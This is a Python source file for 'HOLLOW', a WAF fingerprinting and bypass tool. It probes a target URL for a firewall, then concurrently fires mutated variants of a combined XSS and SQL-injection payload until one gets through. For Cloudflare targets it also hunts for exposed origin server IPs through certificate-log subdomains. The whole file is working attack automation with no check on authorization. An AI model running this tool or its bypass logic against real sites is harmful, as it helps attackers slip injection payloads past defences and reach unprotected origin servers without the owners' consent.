import argparse
import sys
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    sys.exit("Please install requirements: pip install requests colorama")

from core.fingerprint import (
    detect_waf,
    find_origin_ip,
    resolve_subdomains,
    validate_origin_ips,
    request_with_backoff,
)
from core.bypass import suggest_bypass, generate_mutations


def test_single_payload(name, mutated_payload, target, headers):
    """
    Worker function: tests one mutated payload against the target.
    Returns a dict describing the outcome. Never raises — all
    connection/timeout errors are caught and reported as failures.

    Routed through request_with_backoff() so a 429/503 rate-limit
    response during mutation testing gets the same exponential
    backoff + UA rotation treatment as detect_waf()'s requests,
    instead of being misread as a normal WAF block.
    """
    test_url = f"{target}?test={mutated_payload}"
    try:
        response = request_with_backoff(test_url, headers=headers, timeout=5)
        if response.status_code == 200:
            return {
                "name": name,
                "payload": mutated_payload,
                "success": True,
                "status": response.status_code,
                "error": None,
            }
        else:
            return {
                "name": name,
                "payload": mutated_payload,
                "success": False,
                "status": response.status_code,
                "error": None,
            }
    except requests.exceptions.RequestException as e:
        return {
            "name": name,
            "payload": mutated_payload,
            "success": False,
            "status": None,
            "error": str(e),
        }


def run_mutation_tests(mutations, target, headers, max_workers=10):
    """
    Fires up to `max_workers` mutation tests concurrently.
    Prints [BLOCKED]/[BYPASS] as each thread completes.
    On the first bypass, cancels remaining pending futures and
    returns immediately with the winning result.
    """
    winning_result = None

    executor = ThreadPoolExecutor(max_workers=max_workers)
    futures = {
        executor.submit(test_single_payload, name, payload, target, headers): name
        for name, payload in mutations.items()
    }

    try:
        for future in as_completed(futures):
            name = futures[future]
            try:
                result = future.result()
            except Exception as e:
                # Belt-and-suspenders: a worker should never raise since
                # test_single_payload catches RequestException itself,
                # but guard against any unexpected error so one bad
                # thread can't take down the pool.
                print(f"    {Fore.RED}[-] {name} failed (unexpected error: {e})")
                continue

            if result["error"]:
                print(f"    {Fore.RED}[BLOCKED] {result['name']} failed (Connection Error: {result['error']})")
            elif result["success"]:
                print(f"    {Fore.GREEN}[BYPASS] {result['name']} worked! Status: {result['status']} OK")
            else:
                print(f"    {Fore.RED}[BLOCKED] {result['name']} failed. Status: {result['status']}")

            if result["success"]:
                winning_result = result
                # Fail-fast: cancel every future that hasn't started yet.
                # cancel_futures=True (shutdown kwarg) needs Python 3.9+,
                # so cancel pending futures manually for 3.7/3.8 compatibility.
                for pending_future in futures:
                    pending_future.cancel()
                executor.shutdown(wait=False)
                break
    finally:
        # If we broke out early this is a no-op (already shut down);
        # if the loop completed naturally, this cleans up normally.
        executor.shutdown(wait=False)

    return winning_result


def print_banner():
    """Prints HOLLOW's startup ASCII banner, version, tagline, author and repo link."""
    banner = rf"""{Fore.CYAN}{Style.BRIGHT}
  _    _  ____  _      _      ______          __
 | |  | |/ __ \| |    | |    / __ \ \        / /
 | |__| | |  | | |    | |   | |  | \ \  /\  / / 
 |  __  | |  | | |    | |   | |  | |\ \/  \/ /  
 | |  | | |__| | |____| |___| |__| | \  /\  /   
 |_|  |_|\____/|______|______\____/   \/  \/    
{Style.RESET_ALL}{Fore.WHITE}{Style.BRIGHT}        v3.0 — {Fore.RED}WAF Fingerprinting & Bypass Profiler{Style.RESET_ALL}
{Fore.CYAN}        Created by Nilanjan Chowdhury (@CalculusGuy){Style.RESET_ALL}
{Fore.MAGENTA}        github.com/CalculusGuy/HOLLOW{Style.RESET_ALL}
"""
    print(banner)


def main():
    parser = argparse.ArgumentParser(description="Hollow - WAF Fingerprinting & Bypass Profiler")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g., https://example.com)")
    parser.add_argument("--mutate", action="store_true", help="Attempt automated payload mutations to bypass WAF")
    parser.add_argument("--no-banner", action="store_true", help="Suppress the startup banner (useful for scripting/CI)")
    args = parser.parse_args()

    if not args.no_banner:
        print_banner()

    target = args.target
    if not target.startswith("http"):
        target = "https://" + target

    print(f"{Fore.CYAN}[*] Scanning target: {target}")
    print(f"{Fore.CYAN}[*] Probing for WAF signatures...\n")

    result = detect_waf(target)

    if "error" in result:
        print(f"{Fore.RED}[!] Error connecting to target: {result['error']}")
        sys.exit(1)

    if result["waf_detected"]:
        print(f"{Fore.YELLOW}[+] WAF Detected: {Fore.WHITE}{result['waf_detected'].upper()}")
    else:
        print(f"{Fore.GREEN}[+] No obvious WAF detected.")

    if result["blocked"]:
        print(f"{Fore.RED}[!] Attack payload was BLOCKED (Status: {result['attack_status']})")
    else:
        print(f"{Fore.GREEN}[+] Attack payload passed through (Status: {result['attack_status']})")

    # --- MUTATION LOGIC (now concurrent, fail-fast, rate-limit resilient) ---
    if args.mutate and result["blocked"]:
        print(f"\n{Fore.CYAN}[*] --mutate flag detected. Generating payload mutations...")
        original_payload = "<script>alert(1)</script>' OR 1=1 --"
        mutations = generate_mutations(original_payload)

        from core.fingerprint import USER_AGENTS
        headers = {"User-Agent": USER_AGENTS[0]}

        print(f"{Fore.CYAN}[*] Testing {len(mutations)} mutations concurrently (max 10 workers)...")
        winner = run_mutation_tests(mutations, target, headers, max_workers=10)

        if winner:
            print(f"\n    {Fore.GREEN}[+] Winning mutation: {winner['name']} -> {winner['payload']}")
        else:
            print(f"\n    {Fore.RED}[-] No mutation bypassed the WAF.")
    # -------------------------

    # --- ORIGIN IP HUNTING LOGIC ---
    if result["waf_detected"] == "cloudflare":
        domain = target.replace("https://", "").replace("http://", "").split("/")[0]
        print(f"\n{Fore.CYAN}[*] Cloudflare detected. Attempting to find Origin IPs for {domain}...")
        subdomains = find_origin_ip(domain)
        if subdomains:
            print(f"    {Fore.GREEN}[+] Potential bypass subdomains found. Resolving to IPs...")
            resolved = resolve_subdomains(subdomains)

            if resolved:
                for sub, ip in resolved:
                    print(f"        -> {sub} resolves to {ip}")

                print(f"\n    {Fore.CYAN}[*] Validating resolved IPs against the origin (Host-header check)...")
                findings = validate_origin_ips(domain, resolved)

                if findings:
                    print(f"\n    {Fore.GREEN}[+] {len(findings)} exposed origin IP(s) confirmed above.")
                else:
                    print(f"\n    {Fore.RED}[-] No confirmed exposed origin IPs among resolved subdomains.")
            else:
                print(f"    {Fore.RED}[-] None of the subdomains resolved to an IP.")
        else:
            print(f"    {Fore.RED}[-] No subdomains found via crt.sh.")
    # -------------------------------

    print(f"\n{Fore.CYAN}[*] Suggested Bypass Strategies:")
    strategies = suggest_bypass(result["waf_detected"], result["blocked"])
    for strat in strategies:
        print(f"    {Fore.MAGENTA}->{Fore.WHITE} {strat}")


if __name__ == "__main__":
    main()
